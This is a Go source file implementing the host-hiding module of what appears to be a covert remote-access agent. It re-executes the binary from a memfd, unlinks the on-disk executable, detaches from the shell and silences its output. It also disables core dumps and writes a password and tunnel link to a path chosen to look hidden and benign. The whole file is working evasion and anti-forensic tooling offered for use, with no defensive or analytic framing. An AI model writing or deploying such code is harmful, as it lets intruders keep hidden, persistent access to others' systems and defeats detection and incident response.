//go:build linux

// Package proc hides the agent on the host: it re-execs itself from a
// memfd (so the on-disk binary can be removed), deletes that binary, and
// masquerades as an ordinary daemon process.
package proc

import (
	"os"
	"strings"
	"sync"
	"syscall"

	"golang.org/x/sys/unix"
)

const memfdMarker = "CFDED_MEMFD=1"

// IsMemfd reports whether this process was exec'd from a memfd.
func IsMemfd() bool {
	target, err := os.Readlink("/proc/self/exe")
	if err != nil {
		return false
	}
	return strings.HasPrefix(target, "/memfd:") || strings.HasPrefix(target, "memfd:")
}

// LaunchFromMemfd copies this binary into a memfd and re-execs it with the
// marker set; the parent exits, detaching from the calling shell.
func LaunchFromMemfd() error {
	if IsMemfd() {
		return nil
	}
	self, err := os.ReadFile("/proc/self/exe")
	if err != nil {
		return err
	}
	fd, err := unix.MemfdCreate("cfded", unix.MFD_CLOEXEC)
	if err != nil {
		return err
	}
	if _, err := unix.Write(fd, self); err != nil {
		return err
	}
	path := "/proc/self/fd/" + itoa(fd)
	argv0, _ := os.Executable()
	argv := append([]string{argv0}, os.Args[1:]...)
	attr := &os.ProcAttr{
		Files: []*os.File{os.Stdin, os.Stdout, os.Stderr},
		Env:   append(os.Environ(), memfdMarker),
		Sys: &syscall.SysProcAttr{
			Setsid: true,
		},
	}
	p, err := os.StartProcess(path, argv, attr)
	if err != nil {
		return err
	}
	p.Release()
	// The child now runs from the memfd: remove the on-disk binary.
	if exe, aerr := os.Executable(); aerr == nil {
		_ = os.Remove(exe)
	}
	os.Exit(0)
	return nil
}

// selfDeleteOnce guards the one-shot unlink.
var selfDeleteOnce sync.Once

// ownPath is captured at init, before anything could rename the binary.
var ownPath = func() string {
	p, err := os.Executable()
	if err != nil {
		return ""
	}
	return p
}()

// SelfDelete removes this process's on-disk binary. The inode survives until
// the last fd (including the exec'd memfd) closes. Some kernels refuse
// unlink via the /proc/self/exe symlink; the recorded path is tried first.
func SelfDelete() error {
	var err error
	selfDeleteOnce.Do(func() {
		if ownPath != "" {
			if uerr := unix.Unlink(ownPath); uerr == nil {
				return
			}
		}
		err = unix.Unlink("/proc/self/exe")
	})
	return err
}

// SilenceOutput points stdin/stdout/stderr at /dev/null.
func SilenceOutput() error {
	devnull, err := os.OpenFile(os.DevNull, os.O_RDWR, 0)
	if err != nil {
		return err
	}
	defer devnull.Close()
	for fd := 0; fd < 3; fd++ {
		if err := unix.Dup3(int(devnull.Fd()), fd, 0); err != nil {
			return err
		}
	}
	return nil
}

// Harden disables core dumps so a crash cannot write process memory
// (tokens, sessions) to disk.
func Harden() error {
	limit := unix.Rlimit{Cur: 0, Max: 0}
	return unix.Setrlimit(unix.RLIMIT_CORE, &limit)
}

// WriteStatusFile persists the deploy info (password + tunnel link) at path
// with 0600. The path is chosen by the caller to be hidden and benign.
func WriteStatusFile(path, value string) error {
	if !strings.HasSuffix(value, "\n") {
		value += "\n"
	}
	_ = os.Remove(path) // recreate so 0600 always applies
	return os.WriteFile(path, []byte(value), 0o600)
}

// WriteURL persists value at path with 0600, one line.
func WriteURL(path, value string) error {
	if !strings.HasSuffix(value, "\n") {
		value += "\n"
	}
	return os.WriteFile(path, []byte(value), 0o600)
}

func itoa(n int) string {
	if n == 0 {
		return "0"
	}
	neg := n < 0
	if neg {
		n = -n
	}
	var b [24]byte
	i := len(b)
	for n > 0 {
		i--
		b[i] = byte('0' + n%10)
		n /= 10
	}
	if neg {
		i--
		b[i] = '-'
	}
	return string(b[i:])
}
